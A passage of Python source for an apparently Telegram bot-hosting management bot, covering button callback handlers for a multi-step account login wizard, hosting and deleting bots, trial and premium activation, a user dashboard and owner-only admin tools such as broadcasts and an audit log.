                          LinkPreviewOptions(is_disabled=True))
        # Callback screens must never strand the operator on a message with
        # no navigation. Specific flows can still provide their own keyboard.
        if kwargs.get("reply_markup") is None:
            kwargs["reply_markup"] = self._home_only_kb()
        text = self._fancy_text(text)
        kwargs = self._default_parse_mode(text, kwargs)
        try:
            sent = await query.message.reply_text(text, **kwargs)
        except Exception as exc:
            # Dynamic callback content can contain Markdown/HTML characters
            # that Telegram rejects.  Never leave an inline flow dead just
            # because formatting failed: retry the same screen as plain text.
            if "parse entit" not in str(exc).lower():
                raise
            plain_kwargs = dict(kwargs)
            plain_kwargs.pop("parse_mode", None)
            sent = await query.message.reply_text(text, **plain_kwargs)
        uid = getattr(query.from_user, "id", None)
        if uid is not None and track:
            await self._track_buttons_sent(uid, sent)
        # Deterministic cleanup (no race with in-place editors): the tapped
        # message is superseded by this fresh reply, so drop its old buttons
        # AFTER the send completed.
        if track:
            try:
                await self._strip_message_buttons(
                    getattr(query.message, "chat_id", None),
                    getattr(query.message, "message_id", None))
            except Exception:
                pass
        return sent

    async def _track_buttons_sent(self, uid: int, sent):
        """Record a sent button-bearing message; strip the oldest one once
        at least two newer button messages exist."""
        mid = getattr(sent, "message_id", None)
        cid = getattr(sent, "chat_id", None)
        bot = self._initialized_bot()
        if cid is None or mid is None or bot is None:
            return
        queue = self._button_msgs.setdefault(uid, [])
        queue.append((cid, mid))
        while len(queue) > 2:
            old = queue.pop(0)
            try:
                await bot.edit_message_reply_markup(
                    old[0], old[1], reply_markup=None)
            except Exception:
                pass

    async def _track_buttons(self, uid: int, reply_coro):
        """Task body for _reply: await the reply, then track it.
        Returns the sent message (or None)."""
        try:
            sent = await reply_coro
        except Exception:
            return None
        await self._track_buttons_sent(uid, sent)
        return sent

    async def _resolve_sent(self, sent):
        """Await a _reply() result (Task/coroutine) to the sent message."""
        if isinstance(sent, asyncio.Task) or asyncio.iscoroutine(sent):
            try:
                return await sent
            except Exception:
                return None
        return sent

    async def _strip_message_buttons(self, chat_id, message_id):
        bot = self._initialized_bot()
        if bot is None:
            return
        try:
            await bot.edit_message_reply_markup(
                chat_id, message_id, reply_markup=None)
        except Exception:
            pass

    async def _wizard_reply(self, update: Update, flow: LoginFlow,
                            text: str, **kwargs):
        """Edit the single login wizard message instead of spamming new ones.

        Falls back to a fresh message when the wizard is gone (deleted by
        the user / restart / edited elsewhere).
        """
        kb = kwargs.pop("reply_markup", None)
        stages = {
            "api_id": ("1/3", "API ID"),
            "api_hash": ("2/3", "API Hash"),
            "phone": ("3/3", "Phone"),
            "otp": ("4/5", "Login Code"),
            "2fa": ("5/5", "2FA Password"),
        }
        step, label = stages.get(flow.stage, ("", ""))
        if step and not text.startswith("✅") and "Step " not in text:
            text = f"🔐 **CONNECT WIZARD · {step} — {label}**\n\n{text}"
        text = self._fancy_text(text)
        prev = self._wizard.get(flow.user_id)
        bot = self._initialized_bot()
        if prev is not None and bot is not None:
            try:
                await bot.edit_message_text(
                    text, chat_id=prev[0], message_id=prev[1],
                    parse_mode=kwargs.get("parse_mode"),
                    link_preview_options=LinkPreviewOptions(is_disabled=True),
                    reply_markup=kb)
                return
            except Exception:
                pass
        msg = getattr(update, "effective_message", None)
        if msg is None and getattr(update, "callback_query", None):
            msg = update.callback_query.message
        if msg is None:
            return
        kwargs.setdefault("link_preview_options",
                          LinkPreviewOptions(is_disabled=True))
        sent = await msg.reply_text(text, reply_markup=kb, **kwargs)
        cid = getattr(sent, "chat_id", None)
        mid = getattr(sent, "message_id", None)
        if cid is not None and mid is not None:
            self._wizard[flow.user_id] = (cid, mid)

    async def _wizard_edit(self, uid: int, text: str, kb=None):
        """Edit the user's wizard message in place (no update object needed)."""
        prev = self._wizard.get(uid)
        bot = self._initialized_bot()
        if prev is None or bot is None:
            return False
        try:
            await bot.edit_message_text(
                self._fancy_text(text), chat_id=prev[0], message_id=prev[1],
                parse_mode="Markdown",
                link_preview_options=LinkPreviewOptions(is_disabled=True),
                reply_markup=kb)
            return True
        except Exception:
            return False

    async def _send_help_menu(self, query):
        uid = query.from_user.id
        rows = [
            [InlineKeyboardButton("❓ Ask a question",
                                  callback_data="ask")],
            [InlineKeyboardButton("📜 Commands",
                                  callback_data="help_cmds"),
             InlineKeyboardButton("📚 Help Centre",
                                  callback_data="helpcentre")],
            [InlineKeyboardButton("👤 Userbot Guide",
                                  callback_data="guide:ub:0"),
             InlineKeyboardButton("🤖 Hosted Bot Guide",
                                  callback_data="guide:host:0")],
            [InlineKeyboardButton("🎁 Referral Rewards",
                                  callback_data="ref")],
        ]
        if self.db.count_user_tickets(uid) > 0:
            rows.insert(1, [InlineKeyboardButton(
                "🎟️ My Support Cases", callback_data="mytickets")])
        rows.append([InlineKeyboardButton(
            "🔒 Privacy Policy", url=PRIVACY_URL),
            InlineKeyboardButton("📜 Terms", url=TERMS_URL)])
        kb = InlineKeyboardMarkup(rows)
        await self._callback_reply(query, HELP_MENU_TEXT, reply_markup=kb)

    async def _trial_offer(self, update: Update, uid: int, resume: str):
        """Gate shown when the user has no active plan: Free Trial / Premium."""
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("✅ Activate Free Trial",
                                  callback_data="trial_accept")],
            [InlineKeyboardButton("ℹ️ About Free Trial",
                                  callback_data="trial_about"),
             InlineKeyboardButton("⭐ Premium", callback_data="premium")],
        ])
        what = "a userbot" if resume == "connect" else "bots"
        await self._reply(update,
            self._quote_html(
                f"⚪ {font3('NO ACTIVE PLAN')}\n\n"
                f"Hosting {what} on SUPREME requires an active plan:\n\n"
                "• 🟢 **Free Trial** — 7 days, once per 3 months, "
                "limited feature set\n"
                "• ⭐ **Premium** — the full platform, unlocked\n\n"
                "**How would you like to continue?**"),
            parse_mode="HTML", reply_markup=kb)

    async def _on_callback(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        if self._stop_event.is_set():
            return
        try:
            await query.answer()
        except RuntimeError as exc:
            # A callback can race with Application.shutdown(); do not turn
            # that lifecycle race into a user-visible management-bot error.
            if "not properly initialized" in str(exc).lower():
                logger.debug("callback acknowledgement skipped during shutdown")
                return
            raise
        uid = query.from_user.id
        self._capture_profile(update)
        data = query.data
        # NOTE: no fire-and-forget button-strip here anymore. That task
        # raced with handlers that edit the tapped message in place (users
        # dashboard, user card, tickets, my-dashboard): the strip could run
        # AFTER the handler set fresh buttons, wiping them → inline buttons
        # looked dead. Old button messages are now pruned deterministically
        # in _callback_reply / _track_buttons_sent instead.
        if data == "home":
            await self._cmd_start(update, context)
        elif data == "mybots":
            uid_cb = getattr(query.from_user, "id", None) or uid
            await self._send_mybots_dash(uid_cb, query=query)
        elif data.startswith("mng_act:"):
            _, action, ref = data.split(":", 2)
            quid = getattr(query.from_user, "id", None)
            if self.host is None:
                await self._callback_reply(query,
                    "❌ Host management is not available right now.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("🏠 Home", callback_data="home")]]))
                return
            found = self.host.find_bot(ref)
            if found is None:
                await self._callback_reply(query,
                    f"❌ `{ref}` is no longer hosted.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("◀️ Back to my bots",
                                             callback_data="mybots"),
                        InlineKeyboardButton("🏠 Home",
                                             callback_data="home")]]))
                return
            token, _app = found
            owner = self.host.owner_for_token(token)
            if not self._is_owner_admin(quid) and quid != owner:
                await self._callback_reply(query,
                    f"🔐 `{ref}` is not your bot.", parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("◀️ Back to my bots",
                                             callback_data="mybots"),
                        InlineKeyboardButton("🏠 Home",
                                             callback_data="home")]]))
                return
            if not self._is_owner_admin(quid) and self._admin_locked(owner):
                await self._callback_reply(query,
                    "🔒 **Admin has locked your bot controls** — you cannot "
                    "start/stop/restart your hosted bots.\n\nContact support "
                    "if you believe this is a mistake.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("◀️ Back to my bots",
                                             callback_data="mybots"),
                        InlineKeyboardButton("🏠 Home",
                                             callback_data="home")]]))
                return
            if action == "stop":
                ok, msg = await self.host.stop_bot(ref)
            elif action == "start":
                ok, msg = await self.host.start_bot(ref)
            else:
                ok, msg = await self.host.restart_bot(ref)
            note = ("✅ " if ok else "❌ ") + msg
            await self._cmd_mybots_panel(quid, ref, query=query, note=note)
        elif data.startswith("mng_unhost:"):
            ref = data.split(":", 1)[1]
            qmid_u = getattr(query.message, "message_id", None)
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("✅ Yes, unhost it",
                                      callback_data=f"mng_unhost_yes:{ref}"),
                 InlineKeyboardButton("❌ No", callback_data=f"mng:{ref}")],
            ])
            await self._callback_reply(
                query,
                f"🗑 **Unhost `{ref}`?**\n\n"
                "The bot will stop instantly and be removed from the "
                "platform. Use `!unhost` for token-based removal.",
                parse_mode="Markdown", reply_markup=kb)
        elif data.startswith("mng_unhost_yes:"):
            ref = data.split(":", 1)[1]
            quid = getattr(query.from_user, "id", None)
            if self.host is None:
                await self._callback_reply(query, "❌ Not available right now.",
                                           parse_mode="Markdown",
                                           reply_markup=InlineKeyboardMarkup(
                                               [[InlineKeyboardButton(
                                                   "🏠 Home",
                                                   callback_data="home")]]))
                return
            found = self.host.find_bot(ref)
            if found is None:
                await self._callback_reply(query,
                    f"❌ `{ref}` is already unhosted.", parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("◀️ Back to my bots",
                                             callback_data="mybots"),
                        InlineKeyboardButton("🏠 Home",
                                             callback_data="home")]]))
                return
            token, _app = found
            owner = self.host.owner_for_token(token)
            if not self._is_owner_admin(quid) and quid != owner:
                await self._callback_reply(query,
                    f"🔐 `{ref}` is not your bot.", parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("◀️ Back to my bots",
                                             callback_data="mybots"),
                        InlineKeyboardButton("🏠 Home",
                                             callback_data="home")]]))
                return
            ok, msg = await self.host.unhost_bot(quid, ref,
                                                 actor_is_admin=self._is_owner_admin(quid))
            await self._callback_reply(query, ("✅ " if ok else "❌ ") + msg,
                                       parse_mode="Markdown")
            await self._send_mybots_dash(quid, query=query)
        elif data.startswith("mng_token:"):
            ref = data.split(":", 1)[1]
            quid = getattr(query.from_user, "id", None)
            await self._hosted_token_view(query, quid, ref)
        elif data == "mng_guide":
            await self._send_hosted_guide(query)
        elif data.startswith("mng_req:"):
            ref = data.split(":", 1)[1]
            quid = getattr(query.from_user, "id", None)
            self.ticket_pick[quid] = ("support", "bot")
            await self._callback_reply(
                query,
                f"🕊 **Raise a request — `{ref}`**\n\n"
                "Describe your request/issue in one message. Our team will "
                "reply here and in Support.",
                parse_mode="Markdown")
        elif data.startswith("mng:"):
            ref = data.split(":", 1)[1]
            quid = getattr(query.from_user, "id", None)
            await self._cmd_mybots_panel(quid, ref, query=query)
        elif data == "ub_host":
            await self._send_userbot_welcome(update, uid,
                                             query.message.chat_id)
        elif data == "bot_host":
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("🧬 Clone a Bot",
                                      callback_data="bot_host")],
                [InlineKeyboardButton("🏠 Home", callback_data="home")],
            ])
            await self._callback_reply(query,
                "🧬 " + font3("SUPREME BOT HOSTING") + "\n\n"
                "Host any Telegram bot you own, right here — no commands "
                "needed:\n\n"
                "1. Get your bot token from @BotFather → `/mybots` → "
                "**API Token**\n"
                "2. **Paste the token in this chat and send it.**\n\n"
                "Your bot starts instantly. You can then use `/start` on "
                "your bot and control it directly.\n\n"
                "Token format: `123456789:AA...`",
                parse_mode="Markdown", reply_markup=kb)
        elif data == "botdel":
            kb = self._botdel_pick_kb(uid)
            if kb is None:
                await self._callback_reply(query,
                    "📭 No hosted bots on this account yet — host one first.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("🧬 Host a Bot",
                                             callback_data="bot_host"),
                        InlineKeyboardButton("🏠 Home",
                                             callback_data="home")]]))
            else:
                await self._callback_reply(query,
                    "🗑 **Delete a Bot**\n\n"
                    "Tap the bot you want to delete. Deleting will (1) remove "
                    "it from the platform and (2) attempt to delete it from "
                    "@BotFather on Telegram (if the bot belongs to your "
                    "connected account).\n\n"
                    "Save your tokens first via `/token @bot` — deletion is "
                    "permanent.",
                    parse_mode="Markdown", reply_markup=kb)
        elif data.startswith("botdelc:"):
            ref = data.split(":", 1)[1]
            await self._perform_delete(uid, ref, query)
        elif data.startswith("botdel:"):
            ref = data.split(":", 1)[1]
            if ref == "cancel" or not ref:
                await self._cmd_mybots(update, context)
            else:
                kb = InlineKeyboardMarkup([
                    [InlineKeyboardButton("✅ Yes, delete it",
                                          callback_data=f"botdelc:{ref}")],
                    [InlineKeyboardButton("❌ No, cancel",
                                          callback_data="botdel:cancel")],
                ])
                await self._callback_reply(query,
                    f"🗑 **Permanently delete `{ref}`?**\n\n"
                    "This will delete the bot from @BotFather on Telegram "
                    "(if it belongs to your connected account) and remove it "
                    "from the platform.",
                    parse_mode="Markdown", reply_markup=kb)
        elif data == "connect":
            if uid not in self.tos_agreed:
                kb = InlineKeyboardMarkup([[
                    InlineKeyboardButton("✅ Yes", callback_data="tos_yes"),
                    InlineKeyboardButton("❌ No", callback_data="tos_no"),
                ]])
                text = ("📋 " + font3("TERMS & CONDITIONS") + "\n\n"
                        "Before connecting your account, please review and "
                        "accept our <a href=\"" + TERMS_URL + "\">Terms and "
                        "Conditions</a>. Do you agree?")
                await self._callback_reply(query, text, parse_mode="HTML",
                                           reply_markup=kb)
            else:
                await self._begin_login(update, uid, query.message.chat_id)
        elif data == "clone":
            await self._cmd_clone(update, context)
        elif data == "startub":
            await self._cmd_startub(update, context)
        elif data == "tos_yes":
            self.tos_agreed.add(uid)
            await self._callback_reply(query,
                "✅ Thank you for accepting our Terms and Conditions.")
            await self._begin_login(update, uid, query.message.chat_id)
        elif data == "tos_no":
            text = (self._quote_html(
                "📋 " + font3("TERMS & CONDITIONS") + "\n\n"
                "We're sorry, but you cannot proceed without agreeing to our "
                "Terms and Conditions.\n"
                "Your account has not been connected.") +
                f"\n\nYou can review them again via <a href=\"{TERMS_URL}\">"
                "our Terms and Conditions</a>.")
            await self._callback_reply(query, text, parse_mode="HTML")
        elif data == "premium":
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("✅ Yes, I have a code",
                                      callback_data="premium_code_yes")],
                [InlineKeyboardButton("❌ No code yet",
                                      callback_data="premium_code_no")],
                [InlineKeyboardButton("🏠 Home", callback_data="home")],
            ])
            await self._callback_reply(query,
                self._quote_html(
                    f"⭐ {font3('SUPREME PREMIUM')}\n\n"
                    "Premium unlocks the full power of the platform:\n\n"
                    "• 🧬 **More hosted bots** on a single plan\n"
                    "• 🤖 **Advanced automation & AI** features\n"
                    "• 🛡️ **Full network protection** for your bots\n\n"
                    "Activation codes are issued by our administrators.\n\n"
                    "**Do you have a SUPREME OS activation code?**"),
                parse_mode="HTML", reply_markup=kb)
        elif data == "premium_code_yes":
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("← Back", callback_data="premium")],
            ])
            await self._callback_reply(query,
                self._quote_html(
                    f"🔑 {font3('ACTIVATION CODE')}\n\n"
                    "Please send your **activation code** now.\n\n"
                    "Format: `SUPREME-XXXXXX-XXXXXX`\n\n"
                    "Codes are single-use and linked to your Telegram account."),
                parse_mode="HTML", reply_markup=kb)
        elif data == "premium_code_no":
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("📞 Contact Support",
                                      callback_data="support")],
                [InlineKeyboardButton("← Back", callback_data="premium")],
            ])
            text = (self._quote_html(
                    f"📞 {font3('GET A CODE')}\n\n"
                    "Premium codes are issued only by our administrators:\n\n"
                    "1. **Contact an administrator**\n"
                    "2. **Purchase the product** and receive your "
                    "personal activation code\n"
                    "3. Come back here, send the code and **Premium starts "
                    "instantly**\n\n"
                    "Tap **📞 Contact Support** below — your request reaches "
                    "our team as **urgent** and a reply comes right here in "
                    "this bot.\n\n"
                    "Codes are single-use and bound to your Telegram account.")
                + f"\n\nOr use <a href='{SUPPORT_FORM_URL}'>our support "
                  f"form</a>.")
            await self._callback_reply(query, text, parse_mode="HTML",
                                       reply_markup=kb)
        elif data == "cancel_login":
            text = ("❌ **Login cancelled**\n\n"
                    "Nothing was connected and **no session was saved** on "
                    "your account.\n\n"
                    "Whenever you're ready, start a fresh login — it takes "
                    "less than a minute.")
            wizard = self._wizard.get(uid)
            await self._clear_login(uid)
            bot = self._initialized_bot()
            if wizard is not None and bot is not None:
                try:
                    text = self._fancy_text(text)
                    await bot.edit_message_text(
                        text, chat_id=wizard[0], message_id=wizard[1],
                        parse_mode="Markdown",
                        link_preview_options=LinkPreviewOptions(
                            is_disabled=True),
                        reply_markup=self._cancel_done_kb())
                    return
                except Exception:
                    pass
            await self._callback_reply(query, text,
                parse_mode="Markdown",
                reply_markup=self._cancel_done_kb())
        elif data == "resend_code":
            flow = self.logins.get(uid)
            if flow is None:
                await self._callback_reply(query,
                    "❌ No pending login. Tap the button to start one.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
                return
            await self._resend_code(update, flow, query)
        elif data == "trial_about":
            await self._callback_reply(query,
                self._quote_html(
                    f"🟢 {font3('FREE TRIAL — 7 DAYS')}\n\n"
                    "• Valid for **7 days** from the moment you activate it\n"
                    "• **One trial per user** — a new one becomes available "
                    "**every 3 months**\n"
                    "• Covers the **core feature set** of the platform so you "
                    "can experience SUPREME before upgrading\n"
                    "• During the trial your bots run in **isolated mode** — "
                    "separate from the full network experience\n\n"
                    "Tap **Activate Free Trial** to start yours right now."),
                parse_mode="HTML")
        elif data == "trial_accept":
            ok, msg = activate_trial(self.db, uid)
            await self._callback_reply(query, msg)
            if not ok:
                return
            resume = self.pending_gate.pop(uid, None)
            if resume == "connect":
                if uid not in self.tos_agreed:
                    await self._ask_tos(update, uid)
                else:
                    await self._begin_login(update, uid,
                                            query.message.chat_id)
            elif resume == "clone":
                token = self.pending_token.pop(uid, None)
                if token:
                    await self._clone_for(update, token)
            elif resume in ("mybots", "unhost"):
                await self._cmd_mybots(update, context)
        elif data == "help":
            await self._send_help_menu(query)
        elif data == "ref":
            await self._cmd_ref(update, context)
        elif data == "help_cmds":
            await self._callback_reply(query,
                                       self._quote_html(self._commands_text(uid)),
                                       parse_mode="HTML")
        elif data.startswith("guide:"):
            parts = data.split(":")
            kind = parts[1] if len(parts) > 1 else "ub"
            page = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
            if kind not in ("ub", "host"):
                await self._callback_reply(query, "❌ Guide not found.",
                                           reply_markup=self._home_only_kb())
                return
            await self._send_command_guide(query, kind, page)
        elif data == "dash_status":
            await self._dash_refresh(query, uid)
        elif data == "dash_settings":
            owner, s = self._dash_data(uid)
            if owner is None:
                await self._callback_reply(query,
                    "⚪ Not connected. Tap the button to get started.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
                return
            me_id = s.get("me_id") or owner
            session = s.get("session") or f"user_{owner}"
            lines = [
                f"⚙️ {font3('ACCOUNT SETTINGS')}",
                "",
                f"USER ID: `{me_id}`",
                f"Session: `{session.rsplit('.', 1)[0]}`",
                f"🎭 Name: {s.get('me_name') or '-'}",
                f"📱 Phone: `{mask_phone(s['phone'])}`"
                if s.get("phone") else "📱 Phone: -",
                f"⭐ Plan: {tier_banner(self.db, owner)}",
            ]
            await self._dash_refresh(query, uid, "\n".join(lines))
        elif data == "dash_stats":
            owner, s = self._dash_data(uid)
            if owner is None:
                await self._callback_reply(query,
                    "⚪ Not connected. Tap the button to get started.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
                return
            lines = [
                f"📊 {font3('STATISTICS')}",
                "",
                f"⚡ Uptime: {fmt_duration(s.get('uptime') or 0)}",
                f"🔄 Reconnects: {s.get('reconnects') or 0}",
                f"🧵 Active tasks: {s.get('active_tasks') or 0}",
                f"🛡 Safe users: {s.get('safe_users') or 0}",
            ]
            await self._dash_refresh(query, uid, "\n".join(lines))
        elif data == "dash_health":
            owner = self._account_owner_for(uid)
            editor = getattr(query.message, "edit_text", None)
            text = self._health_text(uid)
            text = self._quote_html(text)
            hkb = self._health_kb(uid)
            if editor is not None:
                try:
                    await editor(text, parse_mode="HTML",
                                 link_preview_options=LinkPreviewOptions(
                                     is_disabled=True),
                                 reply_markup=hkb)
                    return
                except Exception:
                    pass
            await self._callback_reply(query, text, parse_mode="HTML",
                                       reply_markup=hkb)
        elif data == "admin_panel":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            kb = self._admin_panel_kb(uid)
            text = (f"{font3('ADMIN PANEL')}\n\n"
                    "Platform owner controls at a glance. Pick an action "
                    "below:")
            await self._callback_reply(query, self._quote_html(text),
                                       parse_mode="HTML", reply_markup=kb)
        elif data in ("admin_runtime", "admin_security", "admin_ops"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            section = {
                "admin_runtime": "runtime",
                "admin_security": "security",
                "admin_ops": "ops",
            }[data]
            await self._callback_reply(
                query,
                self._quote_html(self._admin_control_text(section)),
                parse_mode="HTML",
                reply_markup=self._admin_control_kb(section))
        elif data == "bcast_pick":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            await self._callback_reply(
                query, f"📢 {font3('BROADCAST')}\n\nChoose the channel:",
                parse_mode="HTML", reply_markup=self._bcast_audience_kb())
        elif data.startswith("bc:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            route = data.split(":", 1)[1]
            if route not in ("mgmt", "host", "ub", "all"):
                await self._callback_reply(query, "❌ Unknown route.",
                                   reply_markup=self._home_only_kb())
                return
            labels = {"mgmt": "🤖 Management Bot", "host": "🧬 Hosting Bot",
                      "ub": "🦢 Userbot", "all": "🔰 All"}
            self._bcast_stage_route[uid] = route
            await self._callback_reply(query,
                f"📢 **Broadcast → {labels[route]}**\n\n"
                "Choose how long the broadcast should remain:",
                parse_mode="Markdown",
                reply_markup=self._bcast_dur_kb(route))
        elif data.startswith("bcd:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            _, dur_raw, route = data.split(":", 2)
            if route not in ("mgmt", "host", "ub", "all"):
                return
            labels = {"mgmt": "🤖 Management Bot", "host": "🧬 Hosting Bot",
                      "ub": "🦢 Userbot", "all": "🔰 All"}
            dur = _bcast_dur_secs(dur_raw) if dur_raw != "custom" else -1
            if dur_raw == "custom":
                self._bcast_custom_wait[uid] = route
                self._bcast_wait.pop(uid, None)
                self._bcast_wait_ttl.pop(uid, None)
                await self._callback_reply(query,
                    f"📢 **Broadcast → {labels[route]}**\n\n"
                    "Custom time: first enter the **duration** "
                    "(`10min` / `2h` / `30s` / `45`),\n"
                    "then send the broadcast message separately.\n"
                    "Use `0` for no automatic deletion.\n\n"
                    "_Cancel: /bcast_cancel_")
                return
            if dur < 0:
                return
            self._bcast_custom_wait.pop(uid, None)
            self._bcast_wait[uid] = route
            self._bcast_wait_ts[uid] = time.time()
            self._bcast_wait_ttl[uid] = dur
            ttl_txt = f"**{_bcast_dur_label(dur)}**"
            await self._callback_reply(query,
                f"📢 **Broadcast → {labels[route]}**\n\n"
                f"Auto-delete: {ttl_txt}.\n\n"
                "Please send your **message** here.\n\n"
                "_Cancel with `/bcast_cancel` or the Cancel button._",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("❌ Cancel",
                                         callback_data="bc_cancel")]]))
        elif data == "bc_cancel":
            self._bcast_wait.pop(uid, None)
            self._bcast_wait_ts.pop(uid, None)
            self._bcast_wait_ttl.pop(uid, None)
            self._bcast_custom_wait.pop(uid, None)
            self._bcast_stage_route.pop(uid, None)
            await self._callback_reply(query, "Broadcast cancelled.",
                               parse_mode="Markdown",
                               reply_markup=self._home_only_kb())
        elif data == "admin_audit":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            rows = self.db.audit_log(15)
            back_kb = InlineKeyboardMarkup(
                [[InlineKeyboardButton("🛠️ Admin Panel",
                                       callback_data="admin_panel")]])
            if not rows:
                text = f"{font3('AUDIT LOG')}\n\nNo recorded actions yet."
                await self._callback_reply(query, self._quote_html(text),
                                           parse_mode="HTML",
                                           reply_markup=back_kb)
                return
            import json as _json
            head = f"{font3('AUDIT LOG')} — last {len(rows)}"
            lines = [head, ""]
            for r in rows:
                detail = ""
                try:
                    dd = _json.loads(r["detail"]) if r["detail"] else {}
                    if dd:
                        detail = " · " + ", ".join(
                            f"{k}={v}" for k, v in dd.items())
                except Exception:
                    pass
                target = (f" on `{r['target']}`" if r["target"] else "")
                lines.append(
                    f"• `{r['actor_id']}` → **{r['action']}**{target}"
                    f"{detail} — `{r['created_at']}`")
            lines.append("")
            lines.append("Full list: `!audit 100`")
            await self._callback_reply(
                query, self._quote_html("\n".join(lines)),
                parse_mode="HTML", reply_markup=back_kb)
        elif data == "admin_owners":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            ids = owner_ids(self.db)
            dynamic = {r["telegram_id"] for r in self.db.all_owners()}
            lines = [f"{font3('SUPREME OWNERS')} — {len(ids)}", ""]
            for oid in ids:
                tag = " (dynamic)" if oid in dynamic else (
                    " (me)" if oid == uid else "")
                lines.append(f"• `{oid}`{tag}")
            lines.append("")
            lines.append("Add: `!owneradd <id>` · Remove: `!ownerdel <id>`")
            await self._callback_reply(
                query, self._quote_html("\n".join(lines)),
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup(
                    [[InlineKeyboardButton("🛠️ Admin Panel",
                                           callback_data="admin_panel")]]))
        elif data == "admin_hoststatus":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            if not await self._host_ready(update) or self.host is None:
                await self._callback_reply(query, "Host service not ready.",
                                           reply_markup=self._home_only_kb())
                return
            lines = self.host.status_lines()
            text = f"{font3('HOSTED BOTS')}\n\n" + (
                "\n".join(lines) if lines else "No bots hosted.")
            await self._callback_reply(
                query, self._quote_html(text), parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup(
                    [[InlineKeyboardButton("🔁 Restart All",
                                           callback_data="hoststart_all")],
                     [InlineKeyboardButton("🛠️ Back",
                                           callback_data="admin_panel")]]))
        elif data == "hoststart_all":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            await self._cmd_hoststart(update, context)
        elif data == "dash_start":
            owner, s = self._dash_data(uid)
            if owner is None:
                await self._callback_reply(query,
                    "⚪ Not connected. Tap the button to get started.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
                return
            if self._admin_locked(owner):
                await self._callback_reply(query,
                    "🔒 **Admin has locked your controls** — you cannot start "
                    "your userbot.\n\nContact support if you believe this is "
                    "a mistake.",
                    parse_mode="Markdown",
                    reply_markup=self._dashboard_kb(uid))
                return
            await self.manager.start_instance(owner)
            await self._dash_refresh(query, uid,
                "🚀 Starting userbot... one moment.")
        elif data == "dash_stop":
            owner, s = self._dash_data(uid)
            if owner is None:
                await self._callback_reply(query,
                    "⚪ Not connected. Tap the button to get started.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
                return
            if self._admin_locked(owner):
                await self._callback_reply(query,
                    "🔒 **Admin has locked your controls** — you cannot stop "
                    "your userbot.\n\nContact support if you believe this is "
                    "a mistake.",
                    parse_mode="Markdown",
                    reply_markup=self._dashboard_kb(uid))
                return
            if s.get("status") in (STATUS_STOPPED,):
                await self._callback_reply(query,
                    "⏹️ Your userbot is already stopped.",
                    reply_markup=self._dashboard_kb(uid))
                return
            await self.manager.stop_instance(owner)
            await self._dash_refresh(query, uid,
                f"⏹️ Stopped. Session kept — `!startub` resumes it anytime.")
        elif data == "dash_restart":
            owner, s = self._dash_data(uid)
            if owner is None:
                await self._callback_reply(query,
                    "⚪ Not connected. Tap the button to get started.",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
                return
            if self._admin_locked(owner):
                await self._callback_reply(query,
                    "🔒 **Admin has locked your controls** — you cannot "
                    "restart your userbot.\n\nContact support if you believe "
                    "this is a mistake.",
                    parse_mode="Markdown",
                    reply_markup=self._dashboard_kb(uid))
                return
            await self.manager.restart_instance(owner)
            await self._dash_refresh(query, uid,
                f"🔄 Restarting... one moment.")
        elif data.startswith("udash:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            parts = data.split(":")
            page = 1
            if len(parts) > 1 and parts[1].lstrip("-").isdigit():
                page = max(1, int(parts[1]))
            rows, total, pages, page = self._user_dash_page(page)
            text = self._user_dash_text(rows, total, page, pages)
            text = self._quote_html(text)
            kb = self._user_dash_kb(rows, page, pages, total, uid)
            await self._send_user_dash(uid, page, query=query)
        elif data.startswith("uview:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
